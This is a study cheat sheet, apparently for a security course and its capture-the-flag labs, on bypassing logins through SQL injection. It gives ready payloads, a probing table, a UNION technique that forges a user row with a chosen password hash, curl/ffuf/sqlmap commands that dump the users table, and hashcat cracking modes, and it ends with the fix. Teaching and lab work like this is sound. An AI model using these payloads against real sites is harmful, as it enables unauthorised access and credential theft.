# Login bypass

Server query (typical):
```sql
SELECT * FROM users WHERE username='<u>' AND password='<p>'
```
Hint: "one wrong line and it swings wide", "a little door".

**Idea**: close the username string, make the `WHERE` true, and comment out the password check.
The app then sees "a user came back" and logs you in as that row.

## Steps (username field, any password)

| Step | Username | You see | Means → next |
|---|---|---|---|
| 1 | `'` | DB error / 500 / different "invalid" message | injectable → 2 |
| 2 | `admin'-- -` | logged in as admin | done → look for the flag on the logged-in pages |
| 3 | `' OR 1=1-- -` | logged in as *someone* (first row) | done, or wrong user → 4 |
| 4 | `' OR 1=1 LIMIT 1 OFFSET 1-- -` (2, 3, …) | logged in as the next user | pick the user whose page has the flag |
| 5 | `' OR username LIKE 'adm%'-- -` | logged in as the matching user | target users by name pattern |
| — | still "invalid" on every payload | | try the variants below, then the password field |

**Variants** (when the basic ones fail)
```
admin'#                      MySQL comment
admin'/*                     block comment
' OR '1'='1                  no comment needed (closes with their own quote)
') OR ('1'='1                query uses parentheses:  WHERE (username='<u>')
" OR ""="                    double-quoted strings
' OR 1=1;--                  ; then comment (SQLite/most)
' UNION SELECT 1,'admin','x','admin'-- -   forge a row (match the column count — union-based.md step 1)
```
Password field: `' OR '1'='1`. If the password is hashed in SQL (`password=MD5('<p>')`),
inject in the username only.

## "Bad password." even with `admin'-- -` → the password is checked in code

Many apps don't put the password in SQL. They fetch the user **by name** and compare the hash in
Python/PHP:
```python
row = db.execute(f"SELECT uid, name, password_hash, role FROM employees WHERE name = '{u}'").fetchone()
if not row:                          return "Unknown user."
if row[2] != sha256(p):              return "Bad password."      # ← checked in code
login(row)
```
`manager' -- -` returns manager's row (so you get "Bad password.", **not** "Unknown user."), but
the hash still doesn't match. How to recognise it and what to do:

| You send (account / password) | You see | Means |
|---|---|---|
| `admin` / `x` | Unknown user. | user doesn't exist (enumeration: [user-enumeration](../03-auth/user-enumeration.md)) |
| `manager` / `x` | Bad password. | user exists |
| `zzz'` / `x` | 500 / "something went wrong" | **injectable** (quote broke the SQL) |
| `zzz' OR '1'='1` / `x` | Bad password. | injected condition returned a row → confirmed SQLi, but the hash is checked in code |
| `manager' -- -` / `x` | Bad password. | same: the row came back, the password check is not in SQL |

**Forge the row with UNION** — make the query return a row whose `password_hash` is the hash of a
password **you** choose:
1. Count the columns: `zzz' ORDER BY 1-- -`, `2`, … until 500 (or `UNION SELECT NULL,…` until no 500).
2. Find which column is the hash and the hash type: dump the users table from any UNION point in
   the app (e.g. the search page: `--dump-all` below), or guess from length: 32 hex = MD5,
   40 = SHA1, 64 = SHA256, `$2b$` = bcrypt (can't forge cheaply → crack or take another route).
3. Log in with (account = the forged row, password = `pw`):
   ```
   zzz' UNION SELECT 1,'manager','<hash of pw>','manager'-- -
   python -c "import hashlib;print(hashlib.sha256(b'pw').hexdigest())"   # or md5 / sha1
   ```
   You choose `name` and `role` too: log in as a user/role that doesn't even exist
   (`'director'`, `'admin'`) to unlock pages that check the role.
4. If the hash is unknown/bcrypt: dump the real hashes and crack them
   (`hashcat -m 0` MD5, `-m 100` SHA1, `-m 1400` SHA256, `-m 3200` bcrypt —
   [hashcat-john](../tools/hashcat-john.md)), or use crackstation.net for unsalted ones.

**Why "LIMIT/OFFSET" matters**: `OR 1=1` returns *all* users; the app uses the first row. The
flag is usually on a *specific* user's page (admin's notice, "who's on shift today"). If you land
as the wrong one, select by name (step 2/5) or by position (step 4).

## Script / one-liners
```bash
curl -s -c j -L -d "username=admin'-- -&password=x" $T/login | grep -o 'flag{[^}]*}'
ffuf -u $T/login -X POST -H 'Content-Type: application/x-www-form-urlencoded' \
     -d 'username=FUZZ&password=x' -w wordlists/sqli/auth-bypass.txt -fr 'Invalid'
```
(`-fr 'Invalid'` hides responses containing the failure message → what's left logged in.)

sqlmap on a login form (field names from F12 → Network → Payload):
```bash
sqlmap -u "$T/login" --data "username=a&password=b" -p username --not-string "Invalid" --batch
sqlmap -u "$T/login" --data "username=a&password=b" -p username --batch -T users --dump
```
CSRF token, redirects, JSON logins: [tools/sqlmap.md](../tools/sqlmap.md#login-forms-step-by-step).

## After bypass
The flag is usually on the logged-in page for the *specific* user. If the login works but no flag:
check every page as that user, then the cookies (`role=`), then dump the `users` table with
[union](union-based.md)/[boolean](boolean-blind.md) on the same field.

Seen in: midterm `mt3` (Loans: "Unknown user."/"Bad password.", `manager' -- -` still "Bad password." →
[playbook](../challenges/midterm-2026/mt3-loans/README.md); practice: `challenges/midterm-2026/lab/mt3_loans.py`),
`sqli1` (Staff Portal, SQLite: `' OR 1=1; --` / `admin' -- ` → admin row's `notice` shows the flag),
DVWA/bWAPP/Mutillidae login labs, Juice Shop "Login Admin" (`' OR 1=1--` in email).

## Why it happens
The program builds the SQL **text** by gluing user input into it, so the database parses
part of the input as SQL code. The quote/number you send ends the "data" part early and the rest
is executed. In a login the check is "did the query return a row?", so making the `WHERE` always
true (or cutting off the password part) returns a row without knowing the password.
```python
row = db.execute(f"SELECT * FROM users WHERE username='{u}' AND password='{p}'").fetchone()
if row: login(row)          # u = "admin'-- -"  →  ... username='admin'-- -' AND password='x'
```

## Fix
```python
cur.execute(f"SELECT * FROM t WHERE x = '{v}'")          # vulnerable: v becomes code
cur.execute("SELECT * FROM t WHERE x = ?", (v,))         # fixed: v is always just a value
```
```php
$pdo->query("SELECT * FROM t WHERE x = '" . $_GET['v'] . "'");                 // vulnerable
$st = $pdo->prepare("SELECT * FROM t WHERE x = ?"); $st->execute([$_GET['v']]); // fixed
```
- Fetch the user **by name only** with a parameter, then verify the password in code against a
  slow hash (`bcrypt.checkpw` / Argon2) — the password never goes into SQL.
- Generic "invalid credentials", rate limiting, no DB errors on the page.

**Explain it (exam)**: "Authentication bypass via SQL injection (CWE-89) in the username field: the
quote closes the string literal and `-- ` comments out the password condition, so the query returns
the admin row. Fix: parameterised query + password verification in code."
